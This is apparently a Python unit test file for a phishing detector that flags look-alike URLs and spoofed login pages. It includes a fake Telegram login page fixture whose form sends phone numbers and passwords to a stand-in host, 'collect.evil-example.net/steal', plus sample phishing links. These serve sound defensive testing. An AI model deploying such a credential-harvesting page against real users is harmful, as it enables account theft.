import pathlib
import sys
import unittest

sys.path.insert(0, str(pathlib.Path(__file__).resolve().parents[1]))
from phish_guard import analyze, demo, edit_distance, normalize_label

SPOOF_HTML = """<html><head><title>Telegram Login</title></head><body>
<p>Account suspended. Verify now, enter your login code.</p>
<form action="http://collect.evil-example.net/steal" method="post">
<input type="text" name="phone"><input type="password" name="pw">
</form></body></html>"""

LEGIT_HTML = """<html><head><title>Example</title></head><body>
<form action="/login" method="post">
<input type="password" name="pw"></form></body></html>"""


class TestAcceptance(unittest.TestCase):
    def test_demo_30_spoof_20_legit(self):
        r = demo()
        self.assertEqual(r["spoof_total"], 30)
        self.assertEqual(r["spoof_caught"], 30, r["missed"])
        self.assertEqual(r["legit_total"], 20)
        self.assertEqual(r["false_positives"], [])


class TestUrlSignals(unittest.TestCase):
    def test_leet_brand(self):
        r = analyze("https://te1egram-login.xyz/verify")
        self.assertEqual(r["verdict"], "block")
        self.assertEqual(r["imitated_brand"], "telegram")

    def test_brand_as_subdomain_of_stranger(self):
        r = analyze("https://telegram.org.evil-example.com/login")
        self.assertEqual(r["verdict"], "block")

    def test_at_trick(self):
        r = analyze("https://www.paypal.com@evil-example.net/login")
        self.assertEqual(r["verdict"], "block")
        self.assertTrue(any("@" in f for f in r["findings"]))

    def test_one_letter_off(self):
        r = analyze("https://paypai.com/login")
        self.assertEqual(r["verdict"], "block")

    def test_punycode(self):
        r = analyze("https://xn--telegam-2ya.example.com/")
        self.assertIn(r["verdict"], ("warn", "block"))

    def test_bare_ip_http(self):
        r = analyze("http://185.220.10.5/telegram/login")
        self.assertEqual(r["verdict"], "block")

    def test_shortener_warns_not_blocks(self):
        r = analyze("https://bit.ly/3xYzAbc")
        self.assertEqual(r["verdict"], "warn")

    def test_official_subdomain_ok(self):
        self.assertEqual(analyze("https://web.telegram.org/k/")["verdict"], "ok")
        self.assertEqual(analyze("https://accounts.google.com/")["verdict"], "ok")

    def test_plain_site_ok(self):
        self.assertEqual(analyze("https://example.com/about")["score"], 0)

    def test_no_scheme_input(self):
        self.assertEqual(analyze("te1egram-login.xyz")["verdict"], "block")


class TestHtmlSignals(unittest.TestCase):
    def test_spoof_snapshot(self):
        r = analyze("https://telegram-verify.top/", SPOOF_HTML)
        self.assertEqual(r["verdict"], "block")
        joined = " ".join(r["findings"])
        self.assertIn("另一个域名", joined)
        self.assertIn("明文", joined)

    def test_seed_phrase_ask_blocks(self):
        r = analyze("https://wallet-restore.example.com/",
                    "<p>Enter your seed phrase to restore</p>")
        self.assertEqual(r["verdict"], "block")

    def test_legit_snapshot_not_flagged(self):
        r = analyze("https://example.com/login", LEGIT_HTML)
        self.assertEqual(r["verdict"], "ok")

    def test_brand_text_on_wrong_domain(self):
        r = analyze("https://secure-check.example.net/",
                    "<title>PayPal</title><p>Sign in to PayPal</p>")
        self.assertIn(r["verdict"], ("warn", "block"))


class TestHelpers(unittest.TestCase):
    def test_normalize_leet(self):
        self.assertEqual(normalize_label("te1egram"), "telegram")
        self.assertEqual(normalize_label("paypa1"), "paypal")
        self.assertEqual(normalize_label("g00gle"), "google")

    def test_edit_distance(self):
        self.assertEqual(edit_distance("paypai", "paypal"), 1)
        self.assertGreater(edit_distance("example", "paypal"), 1)


if __name__ == "__main__":
    unittest.main()
